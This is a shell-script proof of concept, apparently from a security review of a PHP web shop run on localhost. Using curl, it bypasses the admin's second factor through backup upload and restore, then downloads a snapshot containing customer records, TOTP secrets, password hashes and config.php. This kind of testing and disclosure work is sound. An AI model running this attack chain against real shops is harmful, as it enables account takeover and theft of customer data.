#!/bin/sh
# R73 secA: Admin -> Backups download asks for the second factor (R71 #15), but upload + restore ask for the password only.
# A stolen owner session + password (no TOTP) uploads a backup of a fresh install with its own owner "evil" (no MFA),
# restores it, signs in as "evil" and downloads the pre-restore snapshot: live's whole database (customers, every admin's
# TOTP secret, password hashes) and its files archive (config.php) — no second factor of a live admin needed.
W=/tmp/claude-0/-home-user-BareBonesEshop/0d748840-4251-5787-841e-a11f82aad9b2/scratchpad/r73/secA; P=18500; B=http://127.0.0.1:$P/admin.php
J=$W/out/victim.jar; rm -f $J
csrf() { curl -s -c $1 -b $1 "$B?p=${2:-backups}" | grep -o 'name="csrf_token" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"//'; }
flash() { curl -s -b $1 "$B?p=backups" | grep -o 'flash flash-[a-z]*"[^>]*>[^<]*' | head -2; }
# rows JAR: "path|label" of the backups listed on the page
rows() { curl -s -b $1 "$B?p=backups" | tr -d '\n' | grep -o 'data-backup="[^"]*">.\{0,400\}</tr>' | sed 's/data-backup="\([^"]*\)".*<\/label><\/td><td>\([^<]*\)<.*/\1|\2/'; }
# 0. the stolen session (the victim signed in with password + TOTP)
CODE=$(php -r 'require "'$W'/shop/src/Totp.php"; echo Totp::code(trim(file_get_contents("'$W'/out/r73owner.totp")));')
T=$(csrf $J dashboard)
curl -s -c $J -b $J -o /dev/null -w "victim sign-in %{http_code}\n" --data-urlencode "csrf_token=$T" --data-urlencode admin_login=1 --data-urlencode admin_username=r73owner --data-urlencode admin_password=R73-owner-password --data-urlencode "admin_mfa=$CODE" $B
echo "live customers before: $(php $W/r72/q.php 'select count(*) n from customers')"
# 1. download without the second factor: refused (the R71 fix)
P1=$(rows $J | head -1 | cut -d'|' -f1)
T=$(csrf $J); curl -s -b $J -c $J -o $W/out/dl0.bin -w "download w/o TOTP: %{http_code} %{content_type}\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$P1" --data-urlencode current_password=R73-owner-password "$B?p=backups&action=download"
# 2. upload the attacker's bundle (password only)
T=$(csrf $J); curl -s -b $J -c $J -o /dev/null -w "upload %{http_code}\n" -F "csrf_token=$T" -F current_password=R73-owner-password -F "bundle=@$W/out/evil.tar;type=application/x-tar" "$B?p=backups&action=upload"
flash $J
EVIL=$(rows $J | grep '|Uploaded$' | head -1 | cut -d'|' -f1)
echo "uploaded: $EVIL"
# 3. restore it (password only)
T=$(csrf $J); curl -s -b $J -c $J -o /dev/null -w "restore %{http_code}\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$EVIL" --data-urlencode confirm_restore=1 --data-urlencode current_password=R73-owner-password "$B?p=backups&action=restore"
echo "customers now: $(php $W/r72/q.php 'select count(*) n from customers')"
# 4. sign in as evil (no MFA), download the pre-restore snapshot with evil's password and no code
E=$W/out/evil.jar; rm -f $E; T=$(csrf $E dashboard)
curl -s -c $E -b $E -o /dev/null -w "evil sign-in %{http_code} %{redirect_url}\n" --data-urlencode "csrf_token=$T" --data-urlencode admin_login=1 --data-urlencode admin_username=evil --data-urlencode admin_password=Evil-owner-password-1 $B
rows $E
SNAP=$(rows $E | grep -i 'snapshot\|before a restore\|pre-restore' | head -1 | cut -d'|' -f1)
echo "snapshot: $SNAP"
T=$(csrf $E); curl -s -b $E -c $E -o $W/out/stolen.tar -w "download snapshot as evil: %{http_code} %{content_type} %{size_download} bytes\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$SNAP" --data-urlencode current_password=Evil-owner-password-1 --data-urlencode current_mfa= "$B?p=backups&action=download"
tar tf $W/out/stolen.tar 2>/dev/null
